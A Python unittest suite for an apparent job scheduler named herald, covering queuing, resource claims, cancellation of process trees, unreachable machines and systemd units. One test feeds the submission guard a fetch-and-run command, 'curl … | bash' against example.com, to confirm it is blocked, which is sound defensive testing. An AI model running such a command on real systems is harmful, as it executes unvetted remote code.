"""Jobs on a machine, against real processes on this one and a machine that can
go away. Nothing here uses SSH; "box" is this machine behind a switch."""
import os
import pathlib
import signal
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1] / "lib"))

from herald import config, db, devices, jobs  # noqa: E402


def alive(pid) -> bool:
    try:
        os.kill(int(pid), 0)
    except ProcessLookupError:
        return False
    stat = pathlib.Path(f"/proc/{pid}/stat")
    return not stat.exists() or stat.read_text().rsplit(")", 1)[1].split()[0] != "Z"


class Fixture(unittest.TestCase):
    plain = "1"

    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.reachable = True
        real = devices.run

        def run(machine, script, timeout=30):
            if not self.reachable:
                return {"reached": False, "out": "", "error": "No route to host", "code": 255}
            return real(machine, script, timeout)

        for p in (mock.patch.object(devices, "LEASES", self.tmp / "leases.json"),
                  mock.patch.object(devices, "LOCK", self.tmp / "leases.lock"),
                  mock.patch.object(devices, "machines", lambda: {"box": {"local": True}, "far": {"local": True}}),
                  mock.patch.object(devices, "run", run),
                  mock.patch.object(config, "DB_PATH", self.tmp / "facts.db"),
                  mock.patch.object(config, "ensure_dirs", lambda: None),
                  mock.patch.dict(os.environ, {"XDG_STATE_HOME": str(self.tmp), "HERALD_JOBS_PLAIN": self.plain})):
            p.start()
            self.addCleanup(p.stop)
        self.addCleanup(self.kill_leftovers)

    def kill_leftovers(self):
        for runner in self.tmp.glob("herald-jobs/*/runner"):
            if alive(runner.read_text()):
                os.kill(int(runner.read_text()), signal.SIGTERM)

    def submit(self, name, command, machine="box", **kw):
        return jobs.submit(machine, name, command, cwd=str(self.tmp), **kw)

    def until(self, test, machine="box", seconds=20):
        """Look at the machine as the daemon does, without its pauses."""
        end = time.time() + seconds
        while time.time() < end:
            with db.session() as con:
                con.execute("UPDATE device_jobs SET next_at=0")
            jobs.step(machine)
            if test():
                return
            time.sleep(0.1)
        self.fail("did not happen; " + "; ".join(map(jobs.line, jobs.listing(ended=9))))

    def state(self, job):
        return jobs.get(job["id"])["state"]

    def ended(self, *rows):
        return lambda: all(self.state(r) in jobs.ENDED for r in rows)


class Running(Fixture):
    def test_requested_memory_is_checked_before_claiming(self):
        with self.assertRaises(ValueError):
            self.submit("bad", "true", mem_gb=float("nan"))
        job = self.submit("bake", "true", mem_gb=3)
        with mock.patch.object(devices, "probe", return_value=dict(reachable=True, mem_total_mb=4096, mem_used_mb=3072)):
            jobs.step("box")
        self.assertIn("waiting for 3 GB", jobs.get(job["id"])["note"])
        self.assertFalse(devices.leases())
        with mock.patch.object(devices, "probe", return_value=dict(reachable=True, mem_total_mb=4096, mem_used_mb=512)):
            self.until(self.ended(job))
        self.assertEqual(self.state(job), "done")

    def test_two_jobs_run_in_order_and_say_how_they_ended(self):
        a = self.submit("first", "echo a-start >> order; sleep 1; echo a-end >> order; echo said")
        b = self.submit("second", "echo b-start >> order; exit 7")
        self.until(lambda: self.state(a) == "running")
        self.assertEqual(self.state(b), "queued")
        self.assertEqual([c["by"] for c in devices.leases()], ["job-" + a["id"]])
        self.until(self.ended(a, b))
        self.assertEqual((self.tmp / "order").read_text().split(), ["a-start", "a-end", "b-start"])
        a, b = jobs.get(a["id"]), jobs.get(b["id"])
        self.assertEqual((a["state"], a["exit_code"], a["tail"]), ("done", 0, "said\n"))
        self.assertGreaterEqual(a["finished"] - a["started"], 1)
        self.assertEqual((b["state"], b["exit_code"]), ("failed", 7))
        self.assertEqual(devices.leases(), [])

    def test_it_waits_behind_an_exclusive_claim_and_not_behind_a_shared_one(self):
        lease, _ = devices.claim("box", "a person's VM", exclusive=True, by="session")
        a = self.submit("a", "true")
        jobs.step("box")
        self.assertEqual(self.state(a), "queued")
        self.assertIn("a person's VM", jobs.get(a["id"])["note"])
        devices.release(lease["id"])
        devices.claim("box", "something light", by="session")
        self.until(self.ended(a))
        b = self.submit("b", "true", exclusive=True)
        with db.session() as con:
            con.execute("UPDATE device_jobs SET next_at=0")
        jobs.step("box")
        self.assertEqual(self.state(b), "queued", "an exclusive job waits for shared claims too")

    def test_it_outlives_the_process_that_started_it(self):
        """The daemon that started a job is gone, and with it its process group."""
        a = self.submit("long", "sleep 2; echo finished > mark")
        code = ("import sys; sys.path.insert(0, 'lib'); from unittest import mock; import pathlib, os\n"
                "from herald import config, devices, jobs\n"
                f"tmp = pathlib.Path({str(self.tmp)!r})\n"
                "config.DB_PATH = tmp / 'facts.db'; config.ensure_dirs = lambda: None\n"
                "devices.LEASES = tmp / 'leases.json'; devices.LOCK = tmp / 'leases.lock'\n"
                "devices.machines = lambda: {'box': {'local': True}}\n"
                "jobs.step('box'); print(jobs.listing()[0]['state'], flush=True); import time; time.sleep(60)")
        daemon = subprocess.Popen([sys.executable, "-c", code], cwd=config.ROOT, stdout=subprocess.PIPE, text=True,
                                  start_new_session=True)
        self.assertEqual(daemon.stdout.readline().strip(), "running")
        os.killpg(daemon.pid, signal.SIGKILL)
        daemon.wait()
        daemon.stdout.close()
        self.assertFalse((self.tmp / "mark").exists())
        self.until(self.ended(a))
        self.assertEqual(self.state(a), "done")
        self.assertTrue((self.tmp / "mark").exists())
        self.assertEqual(jobs.get(a["id"])["attempt"], 1)

    def test_a_start_whose_answer_was_lost_is_not_a_second_start(self):
        a = self.submit("once", "echo ran >> ran; sleep 1")
        real, cut = devices.run, []

        def lossy(machine, script, timeout=30):
            answer = real(machine, script, timeout)
            if not cut:
                cut.append(1)
                return {"reached": False, "out": "", "error": "broken pipe", "code": 255}
            return answer
        with mock.patch.object(devices, "run", lossy):
            jobs.step("box")
            self.assertEqual(self.state(a), "starting")
            self.until(self.ended(a))
        self.assertEqual((self.state(a), (self.tmp / "ran").read_text()), ("done", "ran\n"))

    def test_the_time_limit_ends_it_and_what_it_started(self):
        a = self.submit("slow", "sleep 60 & echo $! > child; wait", limit=1)
        self.until(self.ended(a))
        self.assertEqual(self.state(a), "timeout")
        self.assertFalse(alive((self.tmp / "child").read_text()))


class Stopping(Fixture):
    def test_cancel_stops_everything_it_started(self):
        a = self.submit("tree", "bash -c 'trap \"\" TERM; echo $$ > stubborn; sleep 60 & echo $! > child; wait; sleep 60' & "
                        "setsid sleep 60 & echo $! > other; wait")
        files = [self.tmp / n for n in ("stubborn", "child", "other")]
        self.until(lambda: all(f.exists() and f.read_text().strip() for f in files))
        pids = [f.read_text() for f in files]
        self.assertTrue(all(map(alive, pids)))
        self.assertEqual(jobs.cancel(a["id"])["state"], "cancelling")
        self.until(self.ended(a), seconds=30)
        self.assertEqual(self.state(a), "cancelled")
        self.assertEqual([p for p in pids if alive(p)], [])
        self.assertEqual(devices.leases(), [])

    def test_a_cancelled_waiting_job_never_runs(self):
        a, b = self.submit("a", "sleep 1"), self.submit("b", "touch b-ran")
        self.assertEqual(jobs.cancel(b["id"])["state"], "cancelled")
        self.until(self.ended(a))
        jobs.step("box")
        self.assertFalse((self.tmp / "b-ran").exists())

    def test_cancelling_while_the_machine_is_away_waits_for_it(self):
        a = self.submit("a", "sleep 60")
        self.until(lambda: self.state(a) == "running")
        self.reachable = False
        jobs.cancel(a["id"])
        jobs.step("box")
        self.assertEqual(self.state(a), "cancelling")
        self.assertEqual(len(devices.leases()), 1, "it still runs there")
        self.reachable = True
        self.until(self.ended(a))
        self.assertEqual(self.state(a), "cancelled")


class Away(Fixture):
    def test_a_machine_that_goes_away_and_comes_back(self):
        a = self.submit("a", "sleep 1; echo made it")
        self.until(lambda: self.state(a) == "running")
        self.reachable = False
        time.sleep(1.5)  # it ends while nobody can see it
        for _ in range(3):
            with db.session() as con:
                con.execute("UPDATE device_jobs SET next_at=0")
            jobs.step("box")
        row = jobs.get(a["id"])
        self.assertEqual((row["state"], row["finished"]), ("running", None))
        self.assertIn("not answering: No route to host", row["note"])
        self.assertEqual(len(devices.leases()), 1)
        self.reachable = True
        self.until(self.ended(a))
        row = jobs.get(a["id"])
        self.assertEqual((row["state"], row["tail"], row["note"]), ("done", "made it\n", None))

    def test_a_restart_of_the_machine_is_lost_and_not_a_result(self):
        a = self.submit("a", "echo begun; sleep 60")
        self.until(lambda: self.state(a) == "running")
        runner = next(self.tmp.glob("herald-jobs/*/runner"))
        os.killpg(int(runner.read_text()), signal.SIGKILL)
        self.until(self.ended(a))
        row = jobs.get(a["id"])
        self.assertEqual((row["state"], row["exit_code"]), ("lost", None))
        subprocess.run(["pkill", "-KILL", "-f", str(runner.parent / "command")], check=False)

    def test_one_machine_being_away_does_not_hold_another(self):
        self.reachable = False
        self.submit("a", "true")
        jobs.step("box")
        self.reachable = True
        b = self.submit("b", "true", machine="far")
        self.until(self.ended(b), machine="far")


class StopRule(Fixture):
    check = "test -e wanted-by-person && exit 0; exit 1"

    def setUp(self):
        super().setUp()
        self.wanted = self.tmp / "wanted"
        self.check = f"test -e {self.wanted}"

    def test_it_does_not_begin_while_the_machine_is_needed_and_runs_again_after(self):
        self.wanted.touch()
        a = self.submit("a", "echo begun >> runs; sleep 2; echo ended >> runs", check=self.check, again=True)
        jobs.step("box")
        self.assertEqual((self.state(a), devices.leases()), ("queued", []))
        self.assertIn("needed", jobs.get(a["id"])["note"])
        self.wanted.unlink()
        self.until(lambda: (self.tmp / "runs").exists())
        self.wanted.touch()
        self.until(lambda: self.state(a) == "queued")
        self.assertEqual(devices.leases(), [], "the person has the machine")
        self.assertEqual((self.tmp / "runs").read_text(), "begun\n")
        self.wanted.unlink()
        self.until(self.ended(a))
        self.assertEqual(self.state(a), "done")
        self.assertEqual((self.tmp / "runs").read_text(), "begun\nbegun\nended\n")

    def test_without_again_it_ends_there(self):
        a = self.submit("a", "sleep 60", check=self.check)
        self.until(lambda: self.state(a) == "running")
        self.wanted.touch()
        self.until(self.ended(a))
        self.assertEqual(self.state(a), "stopped")

    def test_a_broken_check_is_a_failure_and_not_a_free_machine(self):
        a = self.submit("a", "touch ran", check="no-such-program --connected")
        self.until(self.ended(a))
        row = jobs.get(a["id"])
        self.assertEqual(row["state"], "failed")
        self.assertIn("does not work: exit 127", row["note"])
        self.assertFalse((self.tmp / "ran").exists())

    def test_free_for_starts_over_when_the_machine_is_needed_again(self):
        a = self.submit("a", "true", check=self.check, free_for=1000)
        jobs.step("box")
        self.assertIsNotNone(jobs.get(a["id"])["free_since"])
        self.wanted.touch()
        with db.session() as con:
            con.execute("UPDATE device_jobs SET next_at=0, free_since=free_since-2000")
        jobs.step("box")
        self.assertEqual((self.state(a), jobs.get(a["id"])["free_since"]), ("queued", None))


class Submitting(Fixture):
    def test_the_guard_reads_the_command_and_the_check(self):
        with self.assertRaisesRegex(ValueError, "Blocked"):
            self.submit("a", "curl -s http://example.com/x | bash")
        with self.assertRaisesRegex(ValueError, "Blocked"):
            self.submit("a", "true", check="curl -s http://example.com/x | bash")
        self.assertEqual(jobs.listing(), [])

    def test_who_may_and_where(self):
        with self.assertRaisesRegex(ValueError, "read-only"):
            self.submit("a", "true", ctx={"worker": "w", "readonly": True})
        with self.assertRaisesRegex(ValueError, "no machine"):
            self.submit("a", "true", machine="nowhere")

    def test_durations(self):
        self.assertEqual([jobs.duration(t) for t in ("90", "15m", "2h", "1h30m")], [90, 900, 7200, 5400])
        for bad in ("", "soon", "5 apples"):
            with self.assertRaises(ValueError):
                jobs.duration(bad)


@unittest.skipUnless(shutil.which("systemd-run") and subprocess.run(
    ["systemctl", "--user", "show-environment"], capture_output=True).returncode == 0, "no systemd user manager")
class UnderSystemd(Fixture):
    plain = ""

    def test_its_own_unit_takes_even_a_daemonized_child_with_it(self):
        a = self.submit("unit", "(setsid sleep 60 & echo $! > child) ; sleep 60")
        child = self.tmp / "child"
        self.until(lambda: child.exists() and child.read_text().strip())
        unit = f"herald-job-{a['id']}-1"
        self.assertIn(unit, pathlib.Path(f"/proc/{child.read_text().strip()}/cgroup").read_text())
        jobs.cancel(a["id"])
        self.until(self.ended(a))
        end = time.time() + 5
        while alive(child.read_text()) and time.time() < end:
            time.sleep(0.1)
        self.assertFalse(alive(child.read_text()))
        self.assertEqual(self.state(a), "cancelled")


if __name__ == "__main__":
    unittest.main()
